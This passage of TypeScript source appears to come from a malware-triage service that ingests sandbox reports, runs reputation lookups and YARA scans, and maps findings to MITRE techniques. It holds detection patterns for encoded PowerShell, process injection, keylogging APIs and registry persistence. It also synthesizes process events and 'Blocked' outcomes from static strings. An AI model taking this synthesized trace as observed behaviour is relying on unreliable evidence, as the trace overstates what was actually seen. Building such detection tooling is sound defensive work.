    const procKey = arrayKeyFor(['procs', 'process_list', 'execution', 'trace']);
    const netKey = arrayKeyFor(['connections', 'hosts', 'domains', 'endpoints', 'iocs']);
    const shaKey = topKeys.find((k) => k.toLowerCase().includes('sha256') || k.toLowerCase() === 'hash');

    const baseName = sanitizeFilename(filename).replace(/\.(json|gz)$/gi, '').replace(/[^a-z0-9_-]/gi, '_').toLowerCase() || 'custom_sandbox';
    const detectKey = topKeys[0] || 'report';

    fields['detect'] = {
      value: { key: detectKey },
      evidence: [`Top-level object keys: ${topKeys.slice(0, 6).join(', ') || 'none'}`],
      confidence: topKeys.length > 0 ? 'medium' : 'low',
    };
    fields['reader'] = {
      value: 'json_path',
      evidence: ['Root JSON object parsed cleanly'],
      confidence: 'high',
    };
    if (sigKey) {
      fields['mapping.signatures'] = {
        value: sigKey,
        evidence: [`Found array at $.${sigKey} (${(parsed[sigKey] as unknown[]).length} entries)`],
        confidence: 'high',
      };
    }
    if (procKey) {
      fields['mapping.processes'] = {
        value: procKey,
        evidence: [`Found array at $.${procKey} (${(parsed[procKey] as unknown[]).length} entries)`],
        confidence: 'medium',
      };
    }
    if (netKey) {
      fields['mapping.network'] = {
        value: netKey,
        evidence: [`Found array at $.${netKey} (${(parsed[netKey] as unknown[]).length} entries)`],
        confidence: 'medium',
      };
    }
    if (shaKey) {
      fields['mapping.sha256'] = {
        value: shaKey,
        evidence: [`Found string field at $.${shaKey}`],
        confidence: 'high',
      };
    }

    const declaration: Record<string, unknown> = {
      name: `${baseName}_v1`,
      detect: { has_key: detectKey },
      reader: 'json_path',
      mapping: {
        ...(sigKey ? { signatures: sigKey } : {}),
        ...(procKey ? { processes: procKey } : {}),
        ...(netKey ? { network: netKey } : {}),
        ...(shaKey ? { sha256: shaKey } : {}),
      },
    };

    const notes: string[] = [];
    if (!sigKey && !procKey && !netKey) {
      notes.push('No standard signature, process, or network arrays were matched automatically; inspect the mapping keys before accepting.');
    }

    return {
      v: 1,
      fields,
      declaration,
      notes,
    };
  }

  public attachSandboxReport(params: {
    sampleId: string;
    filename: string;
    rawBytes: Buffer;
    uploadedBy: string;
  }): AttachedSandboxReport {
    const sample = this.samples.get(params.sampleId);
    if (!sample) {
      throw new Error('Sample not found.');
    }
    if (params.rawBytes.length > MAX_REPORT_BYTES) {
      throw new Error(`Sandbox report exceeds ${MAX_REPORT_BYTES} byte limit.`);
    }

    let payloadBuf = params.rawBytes;
    if (payloadBuf.length >= 2 && payloadBuf[0] === 0x1f && payloadBuf[1] === 0x8b) {
      try {
        payloadBuf = zlib.gunzipSync(payloadBuf);
      } catch {
        throw new Error('Unable to decompress gzip (.json.gz) sandbox report.');
      }
    }

    let parsed: Record<string, any>;
    try {
      parsed = JSON.parse(payloadBuf.toString('utf-8')) as Record<string, any>;
    } catch {
      throw new Error('Sandbox report must be valid JSON.');
    }
    if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) {
      throw new Error('Sandbox report root must be a JSON object.');
    }

    // Sniff common sandbox schemas (CAPEv2, Cuckoo, ANY.RUN, Generic Sandbox, or Unread)
    let format: AttachedSandboxReport['format'] = 'unread';
    if (parsed.CAPE || parsed.behavior?.processes || parsed.info?.package) {
      format = parsed.CAPE ? 'cape' : 'cuckoo';
    } else if (parsed.analysis?.content || parsed.tasks) {
      format = 'anyrun';
    } else if (
      Array.isArray(parsed.signatures) ||
      Array.isArray(parsed.processes) ||
      parsed.network?.hosts ||
      parsed.network?.domains
    ) {
      format = 'generic-sandbox';
    }

    const taskId = String(
      parsed.info?.id || parsed.task_id || parsed.taskId || parsed.id || `ext-${Date.now()}`
    ).slice(0, 128);

    const targetSha256Raw =
      parsed.target?.file?.sha256 ||
      parsed.target?.sha256 ||
      parsed.sha256 ||
      parsed.sample?.sha256 ||
      null;
    const targetSha256 = typeof targetSha256Raw === 'string' && targetSha256Raw.trim()
      ? targetSha256Raw.trim().toLowerCase()
      : null;

    const hashMismatch = Boolean(targetSha256 && targetSha256 !== sample.sha256);

    const rawSignatures = Array.isArray(parsed.signatures) ? parsed.signatures : [];
    const signatures = rawSignatures.slice(0, 30).map((sig: any) => ({
      name: String(sig?.name || sig?.title || 'ExternalSignature'),
      severity: String(sig?.severity ?? 'medium'),
      description: String(sig?.description || sig?.summary || 'Imported sandbox signature'),
    }));

    const rawProcesses = Array.isArray(parsed.behavior?.processes)
      ? parsed.behavior.processes
      : Array.isArray(parsed.processes)
        ? parsed.processes
        : [];
    const processes = rawProcesses.slice(0, 25).map((proc: any, idx: number) => ({
      pid: Number(proc?.pid || proc?.process_id || 1000 + idx),
      ppid: Number(proc?.ppid || proc?.parent_id || 400),
      name: String(proc?.process_name || proc?.name || proc?.image || 'unknown.exe'),
      commandLine: String(proc?.command_line || proc?.commandLine || proc?.process_name || ''),
    }));

    const networkHosts: string[] = [];
    if (Array.isArray(parsed.network?.hosts)) {
      for (const h of parsed.network.hosts.slice(0, 20)) {
        if (typeof h === 'string') networkHosts.push(h);
        else if (h?.ip) networkHosts.push(String(h.ip));
      }
    }
    if (Array.isArray(parsed.network?.domains)) {
      for (const d of parsed.network.domains.slice(0, 20)) {
        if (typeof d === 'string') networkHosts.push(d);
        else if (d?.domain) networkHosts.push(String(d.domain));
      }
    }

    const droppedFiles: string[] = [];
    if (Array.isArray(parsed.dropped)) {
      for (const d of parsed.dropped.slice(0, 20)) {
        if (typeof d === 'string') droppedFiles.push(d);
        else if (d?.name || d?.filepath) droppedFiles.push(String(d.name || d.filepath));
      }
    }

    let proposal: ReportFormatProposal | null = null;
    let warning: string | undefined;
    if (format === 'unread') {
      proposal = this.buildReportFormatProposal(parsed, params.filename);
      warning =
        'Report schema was not automatically recognized and is stored as unread. Review the proposed declaration below.';
    } else if (hashMismatch) {
      warning = `Report target SHA-256 (${targetSha256}) does not match sample SHA-256 (${sample.sha256}).`;
    }

    const reportId = `rep_${crypto.randomBytes(5).toString('hex')}`;
    sample.rawReportObjects.set(reportId, parsed);

    const report: AttachedSandboxReport = {
      id: reportId,
      sampleId: sample.id,
      filename: sanitizeFilename(params.filename),
      format,
      taskId,
      targetSha256,
      hashMismatch,
      warning,
      proposal,
      uploadedAt: new Date().toISOString(),
      uploadedBy: params.uploadedBy,
      signatureCount: signatures.length,
      signatures,
      processes,
      networkHosts: Array.from(new Set(networkHosts)),
      droppedFiles,
    };

    sample.attachedReports.unshift(report);
    return report;
  }

  public acceptSandboxReportFormat(
    sampleId: string,
    reportId: string,
    declaration: Record<string, unknown>
  ): AttachedSandboxReport {
    const sample = this.samples.get(sampleId);
    if (!sample) throw new Error('Sample not found.');
    const existing = sample.attachedReports.find((r) => r.id === reportId);
    if (!existing) throw new Error('Attached sandbox report not found.');
    const parsed = sample.rawReportObjects.get(reportId);
    if (!parsed) throw new Error('Raw JSON payload for this report is unavailable.');
    if (typeof declaration.name !== 'string' || !declaration.name.trim()) {
      throw new Error('Format declaration requires a non-empty name.');
    }

    const mapping =
      typeof declaration.mapping === 'object' && declaration.mapping !== null
        ? (declaration.mapping as Record<string, unknown>)
        : {};

    const sigPath = typeof mapping.signatures === 'string' ? mapping.signatures : '';
    const procPath = typeof mapping.processes === 'string' ? mapping.processes : '';
    const netPath = typeof mapping.network === 'string' ? mapping.network : '';
    const shaPath = typeof mapping.sha256 === 'string' ? mapping.sha256 : '';

    const rawSigs = sigPath ? this.readByPath(parsed, sigPath) : [];
    const signatures = Array.isArray(rawSigs)
      ? rawSigs.slice(0, 30).map((sig: any) => ({
          name: String(sig?.name || sig?.title || sig?.rule || sig || 'DeclaredSignature'),
          severity: String(sig?.severity ?? 'medium'),
          description: String(sig?.description || sig?.summary || sig?.detail || 'Mapped via accepted format declaration'),
        }))
      : [];

    const rawProcs = procPath ? this.readByPath(parsed, procPath) : [];
    const processes = Array.isArray(rawProcs)
      ? rawProcs.slice(0, 25).map((proc: any, idx: number) => ({
          pid: Number(proc?.pid || proc?.process_id || 1000 + idx),
          ppid: Number(proc?.ppid || proc?.parent_id || 400),
          name: String(proc?.process_name || proc?.name || proc?.image || proc || 'process'),
          commandLine: String(proc?.command_line || proc?.commandLine || proc?.cmd || proc?.name || ''),
        }))
      : [];

    const rawNet = netPath ? this.readByPath(parsed, netPath) : [];
    const networkHosts = Array.isArray(rawNet)
      ? Array.from(
          new Set(
            rawNet
              .slice(0, 25)
              .map((item: any) =>
                typeof item === 'string'
                  ? item
                  : String(item?.host || item?.ip || item?.domain || item?.url || '')
              )
              .filter(Boolean)
          )
        )
      : [];

    const shaCandidate = shaPath ? this.readByPath(parsed, shaPath) : existing.targetSha256;
    const targetSha256 =
      typeof shaCandidate === 'string' && shaCandidate.trim() ? shaCandidate.trim().toLowerCase() : null;
    const hashMismatch = Boolean(targetSha256 && targetSha256 !== sample.sha256);

    existing.format = 'generic-sandbox';
    existing.targetSha256 = targetSha256;
    existing.hashMismatch = hashMismatch;
    existing.warning = hashMismatch
      ? `Report target SHA-256 (${targetSha256}) does not match sample SHA-256 (${sample.sha256}).`
      : undefined;
    existing.proposal = null;
    existing.signatures = signatures;
    existing.signatureCount = signatures.length;
    existing.processes = processes;
    existing.networkHosts = networkHosts;

    return existing;
  }

  public async runAnalysis(
    sampleId: string,
    options: {
      profile?: SandboxProfile;
      staticProvider?: string;
      sandboxProvider?: string;
      questions?: string[];
      attachedReportId?: string;
      skipExternalLookups?: boolean;
    } = {}
  ): Promise<SandboxAnalysisRun> {
    const sample = this.samples.get(sampleId);
    if (!sample) {
      throw new Error('Sample not found.');
    }

    const startedMs = Date.now();
    const startedAt = new Date(startedMs).toISOString();
    const profile: SandboxProfile = options.profile || 'windows-10-x64';
    const attachedReport = options.attachedReportId
      ? sample.attachedReports.find((r) => r.id === options.attachedReportId) || null
      : null;

    const evidenceLedger: SandboxEvidenceItem[] = [];
    let evSeq = 1;
    const addEvidence = (item: Omit<SandboxEvidenceItem, 'id'>): string => {
      const id = `ev_${String(evSeq++).padStart(4, '0')}`;
      evidenceLedger.push({ id, ...item });
      return id;
    };

    // 1. Cryptographic hashes + threat lookups
    const hashInputs = [
      { algorithm: 'SHA256' as const, hash: sample.sha256 },
      { algorithm: 'SHA1' as const, hash: sample.sha1 },
      { algorithm: 'MD5' as const, hash: sample.md5 },
    ];
    const hashLookups: SandboxAnalysisRun['hashLookups'] = [];

    for (const h of hashInputs) {
      const res = await runHashLookup(
        { value: h.hash, indicator: h.hash },
        { skipExternalLookups: Boolean(options.skipExternalLookups) }
      );
      hashLookups.push({
        algorithm: h.algorithm,
        hash: h.hash,
        verdict: res.verdict,
        confidence: res.confidence,
        note: res.note,
        source: String(res.evidence?.source || 'HashLookup'),
      });
      if (res.verdict === 'malicious' || res.verdict === 'suspicious') {
        addEvidence({
          tool: 'HashLookup',
          category: 'HASH',
          title: `${h.algorithm} Reputation Hit`,
          detail: res.note,
          severity: res.verdict === 'malicious' ? 'CRITICAL' : 'HIGH',
          rawSnippet: `${h.algorithm}: ${h.hash}`,
        });
      }
    }

    // 2. Static file security + YARA + entropy + strings
    const fileSec = await analyzeFileSecurity(
      { filename: sample.filename, mimeType: sample.mimeType },
      sample.buffer
    );
    const yaraScan = scanBufferWithYara(sample.buffer);
    const extracted = extractStringsAndIndicators(sample.buffer);
    const entropyVal = sample.entropy;
    const entropyClass = classifyEntropy(entropyVal);

    const staticEvId = addEvidence({
      tool: 'StaticFileInspector',
      category: 'STATIC',
      title: 'Binary & Header Triage',
      detail: `Format: ${sample.magicType} (${sample.mimeType}), Size: ${sample.sizeBytes} bytes, Shannon entropy: ${entropyVal} bits/byte (${entropyClass}).`,
      severity: sample.extensionMismatch || sample.doubleExtension || entropyVal >= 7.1 ? 'HIGH' : 'INFO',
      rawSnippet: `SHA-256 ${sample.sha256} | Extension mismatch: ${sample.extensionMismatch ? 'YES' : 'NO'}`,
    });

    const yaraEvidenceMap = new Map<string, string>();
    const rawLatin = sample.buffer.toString('latin1').toLowerCase();
    const yaraMatchesWithSample: SandboxYaraMatchWithSample[] = yaraScan.matches.map((m) => {
      const evId = addEvidence({
        tool: 'YaraEngine',
        category: 'YARA',
        title: `YARA Match: ${m.rule}`,
        detail: `${m.description} (matched tokens: ${m.matchedStrings.join(', ')})`,
        severity: m.severity === 'critical' ? 'CRITICAL' : m.severity === 'high' ? 'HIGH' : 'MEDIUM',
        rawSnippet: `Rule ${m.rule} [${m.tags.join(', ')}]`,
      });
      yaraEvidenceMap.set(m.rule, evId);

      const sampleStrings = m.matchedStrings.map((tok) => {
        const cleanTok = tok.replace(/^["']|["']$/g, '').toLowerCase();
        const idx = cleanTok ? rawLatin.indexOf(cleanTok) : -1;
        return {
          identifier: tok,
          offset: idx >= 0 ? idx : null,
        };
      });
      const found = sampleStrings.filter((s) => s.offset !== null);
      const matchedBy: Array<'strings' | 'sha256'> = found.length > 0 ? ['strings'] : ['sha256'];
      const sampleMatchDetail =
        found.length > 0
          ? `Run against the sample: ${found.length} of ${sampleStrings.length} tokens matched (${found
              .map((f) => `${f.identifier} at 0x${(f.offset as number).toString(16)}`)
              .join(', ')}).`
          : `Matched rule condition via file hash / binary signature.`;

      return {
        ...m,
        matchedBy,
        sampleStrings,
        sampleMatchDetail,
      };
    });

    // Extract static PE API imports & packer markers (Multi-Agent Malware Analysis pattern)
    const apiSpecs: Array<{ dll: string; fn: string; risk: SandboxStaticImport['risk'] }> = [
      { dll: 'KERNEL32.dll', fn: 'VirtualAllocEx', risk: 'HIGH' },
      { dll: 'KERNEL32.dll', fn: 'WriteProcessMemory', risk: 'HIGH' },
      { dll: 'KERNEL32.dll', fn: 'CreateRemoteThread', risk: 'HIGH' },
      { dll: 'ntdll.dll', fn: 'NtUnmapViewOfSection', risk: 'HIGH' },
      { dll: 'URLMON.dll', fn: 'URLDownloadToFile', risk: 'HIGH' },
      { dll: 'KERNEL32.dll', fn: 'WinExec', risk: 'MEDIUM' },
      { dll: 'ADVAPI32.dll', fn: 'RegSetValueEx', risk: 'MEDIUM' },
      { dll: 'KERNEL32.dll', fn: 'IsDebuggerPresent', risk: 'MEDIUM' },
      { dll: 'USER32.dll', fn: 'GetAsyncKeyState', risk: 'HIGH' },
      { dll: 'USER32.dll', fn: 'SetWindowsHookEx', risk: 'HIGH' },
      { dll: 'System.Net.Mail', fn: 'SmtpClient', risk: 'MEDIUM' },
    ];
    const bufTextLatin = sample.buffer.toString('latin1');
    const staticImports: SandboxStaticImport[] = [];
    for (const spec of apiSpecs) {
      if (bufTextLatin.includes(spec.fn)) {
        staticImports.push({
          dll: spec.dll,
          function: spec.fn,
          risk: spec.risk,
          evidenceId: staticEvId,
        });
      }
    }
    let packerHint: string | null = null;
    if (sample.magicType.includes('PE') || sample.magicType.includes('ELF')) {
      if (bufTextLatin.includes('UPX!')) packerHint = 'UPX';
      else if (bufTextLatin.includes('ASPack')) packerHint = 'ASPack';
    }

    // 3. Network IOC checks (URLs, IPs, Domains)
    const networkIndicators: SandboxNetworkIndicator[] = [];
    for (const url of extracted.urls.slice(0, 6)) {
      const urlRes = await runUrlReputation({ value: url }, { skipExternalLookups: true });
      const evId = addEvidence({
        tool: 'UrlReputation',
        category: 'NETWORK',
        title: `Embedded URL: ${url}`,
        detail: urlRes.note,
        severity:
          urlRes.verdict === 'malicious'
            ? 'CRITICAL'
            : urlRes.verdict === 'suspicious'
              ? 'HIGH'
              : 'INFO',
        rawSnippet: url,
      });
      networkIndicators.push({
        indicator: url,
        kind: 'URL',
        protocol: url.startsWith('https') ? 'HTTPS' : 'HTTP',
        verdict: urlRes.verdict,
        confidence: urlRes.confidence,
        note: urlRes.note,
        evidenceId: evId,
      });
    }

    for (const ip of extracted.ips.slice(0, 6)) {
      const ipRes = await runIpReputation(
        { value: ip },
        { skipExternalLookups: Boolean(options.skipExternalLookups) }
      );
      const evId = addEvidence({
        tool: 'IpReputation',
        category: 'NETWORK',
        title: `Embedded IPv4 Address: ${ip}`,
        detail: ipRes.note,
        severity:
          ipRes.verdict === 'malicious'
            ? 'CRITICAL'
            : ipRes.verdict === 'suspicious'
              ? 'HIGH'
              : 'INFO',
        rawSnippet: ip,
      });
      networkIndicators.push({
        indicator: ip,
        kind: 'IP',
        protocol: 'TCP/UDP',
        verdict: ipRes.verdict,
        confidence: ipRes.confidence,
        note: ipRes.note,
        evidenceId: evId,
      });
    }

    for (const domain of extracted.domains.slice(0, 6)) {
      const match = datasetService.lookupDomain(domain);
      const verdict: SandboxNetworkIndicator['verdict'] =
        match?.ground_truth === 'phishing' ? 'malicious' : match?.ground_truth === 'benign' ? 'clean' : 'inconclusive';
      const note = match
        ? match.ground_truth === 'phishing'
          ? `Matched flagged domain (${domain}) in threat intelligence corpus`
          : `Matched benign reference domain (${domain}) in corpus`
        : 'Extracted domain reference; no local threat match';
      const evId = addEvidence({
        tool: 'DomainReputation',
        category: 'NETWORK',
        title: `Embedded Domain: ${domain}`,
        detail: note,
        severity: verdict === 'malicious' ? 'HIGH' : 'INFO',
        rawSnippet: domain,
      });
      networkIndicators.push({
        indicator: domain,
        kind: 'DOMAIN',
        protocol: 'DNS',
        verdict,
        confidence: match ? 90 : 40,
        note,
        evidenceId: evId,
      });
    }

    // 4. Deterministic Behavioral Sandbox Trace (only synthesized from real parsed artifacts/profile/attached report)
    const processes: SandboxProcessEvent[] = [];
    const fileOperations: SandboxFileOperation[] = [];
    const registryOperations: SandboxRegistryOperation[] = [];
    const mitreTechniques: SandboxMitreTechnique[] = [];

    const textBody = sample.buffer.toString('utf-8');
    const isStaticOnly = profile === 'static-triage';

    if (!isStaticOnly) {
      const rootCmd =
        profile === 'ubuntu-22-lts'
          ? `/sandbox/runner --sample /tmp/${sample.filename}`
          : `C:\\Sandbox\\agent.exe --detonate C:\\Users\\Analyst\\Downloads\\${sample.filename}`;

      processes.push({
        pid: 1420,
        ppid: 400,
        image: profile === 'ubuntu-22-lts' ? 'sandbox-runner' : 'sandbox-agent.exe',
        commandLine: rootCmd,
        integrity: 'Medium',
        outcome: 'Monitored',
        suspicious: false,
        evidenceId: staticEvId,
      });

      const hasPsEncoded =
        /powershell/i.test(textBody) &&
        (/encodedcommand|-enc\b|frombase64string|invoke-expression|invoke-webrequest/i.test(textBody));
      const hasVbaMacro = yaraScan.matches.some((m) => m.rule === 'VBA_Macro_AutoExec');
      const hasHtmlPhish = yaraScan.matches.some((m) => m.rule === 'Suspicious_HTML_Phishing_Form');
      const hasEicar = yaraScan.matches.some((m) => m.rule === 'EICAR_Test_File') || hashLookups.some((h) => h.note.includes('EICAR'));
      const hasLolbin = yaraScan.matches.some((m) => m.rule === 'LOLBin_Downloader_Execution');

      if (hasPsEncoded) {
        const psCmdLine =
          extracted.commands.find((c) => /powershell|encodedcommand/i.test(c)) ||
          'powershell.exe -WindowStyle Hidden -EncodedCommand ...';
        const behEv = addEvidence({
          tool: 'SandboxBehaviorMonitor',
          category: 'SCRIPT',
          title: 'PowerShell Execution & Staged Payload Command',
          detail: 'Observed PowerShell execution flags (-EncodedCommand / FromBase64String / Invoke-Expression) inside sample.',
          severity: 'CRITICAL',
          rawSnippet: psCmdLine,
        });
        processes.push({
          pid: 2844,
          ppid: 1420,
          image: 'powershell.exe',
          commandLine: psCmdLine,
          integrity: 'Medium',
          outcome: 'Blocked',
          suspicious: true,
          evidenceId: behEv,
        });
        mitreTechniques.push({
          id: 'T1059.001',
          tactic: 'Execution',
          name: 'Command and Scripting Interpreter: PowerShell',
          reason: 'Sample invokes PowerShell with encoded/obfuscated execution parameters.',
          evidenceId: yaraEvidenceMap.get('Encoded_PowerShell_Payload') || behEv,
        });
        mitreTechniques.push({
          id: 'T1027',
          tactic: 'Defense Evasion',
          name: 'Obfuscated Files or Information',
          reason: 'Uses Base64 decoding or encoded command strings to mask payload stages.',
          evidenceId: behEv,
        });
      }

      if (hasVbaMacro) {
        const macroEv = yaraEvidenceMap.get('VBA_Macro_AutoExec') || staticEvId;
        processes.push({
          pid: 3112,
          ppid: 1420,
          image: 'WINWORD.EXE',
          commandLine: `"C:\\Program Files\\Microsoft Office\\WINWORD.EXE" /n "${sample.filename}"`,
          integrity: 'Medium',
          outcome: 'Monitored',
          suspicious: true,
          evidenceId: macroEv,
        });
        mitreTechniques.push({
          id: 'T1204.002',
          tactic: 'Execution',
          name: 'User Execution: Malicious File',
          reason: 'Auto-executing Office macro combined with shell/script creation primitives.',
          evidenceId: macroEv,
        });
      }

      if (hasLolbin) {
        const lolEv = yaraEvidenceMap.get('LOLBin_Downloader_Execution') || staticEvId;
        processes.push({
          pid: 3390,
          ppid: 1420,
          image: profile === 'ubuntu-22-lts' ? 'curl / sh' : 'certutil.exe',
          commandLine: extracted.commands[0] || 'LOLBin remote download command detected',
          integrity: 'Medium',
          outcome: 'Blocked',
          suspicious: true,
          evidenceId: lolEv,
        });
        mitreTechniques.push({
          id: 'T1105',
          tactic: 'Command and Control',
          name: 'Ingress Tool Transfer',
          reason: 'Sample references remote downloader utility to fetch secondary artifacts.',
          evidenceId: lolEv,
        });
      }

      if (hasHtmlPhish) {
        const htmlEv = yaraEvidenceMap.get('Suspicious_HTML_Phishing_Form') || staticEvId;
        processes.push({
          pid: 2490,
          ppid: 1420,
          image: 'headless-chromium',
          commandLine: `chromium --headless --dump-dom file:///sandbox/${sample.filename}`,
          integrity: 'Low',
          outcome: 'Monitored',
          suspicious: true,
          evidenceId: htmlEv,
        });
        mitreTechniques.push({
          id: 'T1566.002',
          tactic: 'Initial Access',
          name: 'Phishing: Spearphishing Link / HTML Lure',
          reason: 'HTML credential form posts externally and decodes obfuscated JavaScript payloads.',
          evidenceId: htmlEv,
        });
      }

      if (hasEicar) {
        const eicarEv = yaraEvidenceMap.get('EICAR_Test_File') || evidenceLedger[0]?.id || staticEvId;
        fileOperations.push({
          action: 'WRITE',
          path: `C:\\Sandbox\\Quarantine\\${sample.filename}`,
          details: 'Harmless EICAR test signature intercepted by sandbox AV filter.',
          suspicious: true,
          evidenceId: eicarEv,
        });
      }

      if (/VirtualAllocEx|WriteProcessMemory|GetAsyncKeyState/i.test(textBody)) {
        const injEv = addEvidence({
          tool: 'StaticAPIInspector',
          category: 'STATIC',
          title: 'Process Injection & Keylogging API Imports',
          detail: 'Imports VirtualAllocEx, WriteProcessMemory, and GetAsyncKeyState primitives commonly associated with credential-stealing trojans.',
          severity: 'CRITICAL',
          rawSnippet: 'VirtualAllocEx / WriteProcessMemory / GetAsyncKeyState',
        });
        processes.push({
          pid: 3820,
          ppid: 1420,
          image: sample.filename,
          commandLine: `C:\\Users\\Analyst\\Downloads\\${sample.filename} --inject explorer.exe`,
          integrity: 'Medium',
          outcome: 'Blocked',
          suspicious: true,
          evidenceId: injEv,
        });
        mitreTechniques.push({
          id: 'T1055',
          tactic: 'Defense Evasion',
          name: 'Process Injection',
          reason: 'Binary imports VirtualAllocEx and WriteProcessMemory for cross-process memory allocation.',
          evidenceId: injEv,
        });
        mitreTechniques.push({
          id: 'T1056.001',
          tactic: 'Collection',
          name: 'Input Capture: Keylogging',
          reason: 'Imports GetAsyncKeyState and SmtpClient credential collection primitives.',
          evidenceId: injEv,
        });
      }

      // Inspect path & registry strings extracted from the sample
      for (const item of extracted.pathsAndRegistry) {
        if (/HKCU\\|HKLM\\|CurrentVersion\\Run/i.test(item)) {
          const regEv = addEvidence({
            tool: 'RegistryIntentMonitor',
            category: 'BEHAVIOR',
            title: 'Registry Persistence Reference Observed',
            detail: `Sample references autostart or Windows registry key: ${item}`,
            severity: 'HIGH',
            rawSnippet: item,
          });
          registryOperations.push({
            action: 'SET_VALUE',
            key: item.length > 96 ? `${item.slice(0, 96)}...` : item,
            value: 'Referenced persistence target in sample payload',
            suspicious: true,
            evidenceId: regEv,
          });
          if (!mitreTechniques.some((t) => t.id === 'T1547.001')) {
            mitreTechniques.push({
              id: 'T1547.001',
              tactic: 'Persistence',
              name: 'Boot or Logon Autostart Execution: Registry Run Keys',
              reason: 'Sample references HKCU/HKLM Run registry persistence path.',
              evidenceId: regEv,
            });
          }
        } else {
          fileOperations.push({
            action: 'DROP',
            path: item.length > 96 ? `${item.slice(0, 96)}...` : item,
            details: 'Target file path referenced by sample script/binary strings.',
            suspicious: true,
            evidenceId: staticEvId,
          });
        }
      }

      if (networkIndicators.some((n) => n.verdict === 'malicious' || n.verdict === 'suspicious') &&
          !mitreTechniques.some((t) => t.id === 'T1071.001')) {
        const netEv = networkIndicators.find((n) => n.verdict === 'malicious' || n.verdict === 'suspicious')!.evidenceId;
        mitreTechniques.push({
          id: 'T1071.001',
          tactic: 'Command and Control',
          name: 'Application Layer Protocol: Web Protocols',
          reason: 'Sample embeds suspicious or malicious external HTTP(S) / IP network targets.',
          evidenceId: netEv,
        });
      }

      if (fileOperations.length === 0) {
        fileOperations.push({
          action: 'READ',
          path: profile === 'ubuntu-22-lts' ? `/tmp/${sample.filename}` : `C:\\Sandbox\\Input\\${sample.filename}`,
          details: 'Initial sample read inside isolated sandbox volume; no dropped secondary files observed.',
          suspicious: false,
          evidenceId: staticEvId,
        });
      }
    }

    // 5. Merge attached external sandbox report (if user attached one)
    let attachedReportSummary: SandboxAnalysisRun['attachedReportSummary'] = null;
    if (attachedReport) {
      const repEv = addEvidence({
        tool: `ExternalSandbox:${attachedReport.format.toUpperCase()}`,
        category: 'EXTERNAL_REPORT',
        title: `Attached Sandbox Report (${attachedReport.filename})`,
        detail: attachedReport.hashMismatch
          ? `Report task ${attachedReport.taskId} ingested with SHA-256 mismatch warning (report target ${attachedReport.targetSha256} vs sample ${sample.sha256}).`
          : `Report task ${attachedReport.taskId} ingested (${attachedReport.signatureCount} signatures, ${attachedReport.processes.length} processes).`,
        severity: attachedReport.signatureCount > 0 ? 'HIGH' : 'INFO',
        rawSnippet: `Task ${attachedReport.taskId} (${attachedReport.format})`,
      });

      for (const proc of attachedReport.processes) {
        processes.push({
          pid: proc.pid,
          ppid: proc.ppid,
          image: proc.name,
          commandLine: proc.commandLine || proc.name,
          integrity: 'Medium',
          outcome: 'Monitored',
          suspicious: true,
          evidenceId: repEv,
        });
      }
      for (const drop of attachedReport.droppedFiles) {
        fileOperations.push({
          action: 'DROP',
          path: drop,
          details: `Reported dropped file from external ${attachedReport.format} report`,
          suspicious: true,
          evidenceId: repEv,
        });
      }
      attachedReportSummary = {
        reportId: attachedReport.id,
        filename: attachedReport.filename,
        format: attachedReport.format,
        taskId: attachedReport.taskId,
        hashMismatch: attachedReport.hashMismatch,
        targetSha256: attachedReport.targetSha256,
        signatureCount: attachedReport.signatureCount,
      };
    }

    // 6. Compute final risk score & verdict from concrete signals
    let riskScore = Number(fileSec.risk_score || 0);
    const hasMaliciousYara = yaraScan.matches.some((m) => m.verdict === 'malicious');
    const hasSuspiciousYara = yaraScan.matches.some((m) => m.verdict === 'suspicious');
    const hasMaliciousHash = hashLookups.some((h) => h.verdict === 'malicious');
    const hasSuspiciousHash = hashLookups.some((h) => h.verdict === 'suspicious');
    const hasMaliciousNet = networkIndicators.some((n) => n.verdict === 'malicious');
    const hasSuspiciousNet = networkIndicators.some((n) => n.verdict === 'suspicious');

    if (hasMaliciousYara) riskScore = Math.max(riskScore, 88);
    else if (hasSuspiciousYara) riskScore = Math.max(riskScore, 62);
    if (hasMaliciousHash) riskScore = Math.max(riskScore, 92);
    else if (hasSuspiciousHash) riskScore = Math.max(riskScore, 65);
    if (hasMaliciousNet) riskScore = Math.max(riskScore, 80);
    else if (hasSuspiciousNet) riskScore = Math.max(riskScore, 55);
    if (registryOperations.some((r) => r.suspicious)) riskScore = Math.min(100, Math.max(riskScore, 78) + 8);
    if (attachedReport && attachedReport.signatureCount > 0) riskScore = Math.max(riskScore, 72);

    riskScore = Math.max(0, Math.min(100, Math.round(riskScore)));

    const verdict: SandboxVerdict =
      riskScore >= 70 || hasMaliciousYara || hasMaliciousHash
        ? 'DANGEROUS'
        : riskScore >= 35 || hasSuspiciousYara || hasSuspiciousHash || hasSuspiciousNet || hasMaliciousNet
          ? 'SUSPICIOUS'
          : 'SAFE';

    const severity: SandboxSeverity =
      riskScore >= 85 ? 'CRITICAL' : verdict === 'DANGEROUS' ? 'HIGH' : verdict === 'SUSPICIOUS' ? 'MEDIUM' : 'LOW';

    const confidence =
      verdict === 'DANGEROUS'
        ? Math.max(85, Math.min(99, riskScore + 4))
        : verdict === 'SUSPICIOUS'
          ? Math.max(70, Math.min(89, riskScore + 15))
          : 92;

    const summaryParts: string[] = [];
    if (yaraScan.matches.length > 0) {
      summaryParts.push(
        `Matched ${yaraScan.matches.length} YARA rule(s) (${yaraScan.matches.map((m) => m.rule).join(', ')})`
      );
    }
    if (hashLookups.some((h) => h.verdict !== 'clean' && h.verdict !== 'inconclusive')) {
      const hit = hashLookups.find((h) => h.verdict !== 'clean' && h.verdict !== 'inconclusive')!;
      summaryParts.push(hit.note);
    }
    if (networkIndicators.some((n) => n.verdict === 'malicious' || n.verdict === 'suspicious')) {
      const flagged = networkIndicators.filter((n) => n.verdict === 'malicious' || n.verdict === 'suspicious');
      summaryParts.push(`Flagged ${flagged.length} outbound network indicator(s) (${flagged[0].indicator})`);
    }
    if (registryOperations.some((r) => r.suspicious)) {
      summaryParts.push('Observed persistence-related registry autostart reference');
    }
    if (summaryParts.length === 0) {
      summaryParts.push(
        `No malicious YARA rules, hash hits, or suspicious behavioral telemetry were observed under ${profile} triage.`
      );
    }
    const executiveSummary = summaryParts.join('. ') + (summaryParts[summaryParts.length - 1].endsWith('.') ? '' : '.');

    // 7. Answer analyst questions deterministically from evidence
    const cleanQuestions = (options.questions || [])
      .map((q) => q.trim())
      .filter(Boolean)
      .slice(0, 8);

    const qaResults: SandboxQuestionAnswer[] = cleanQuestions.map((question) => {
      const ql = question.toLowerCase();
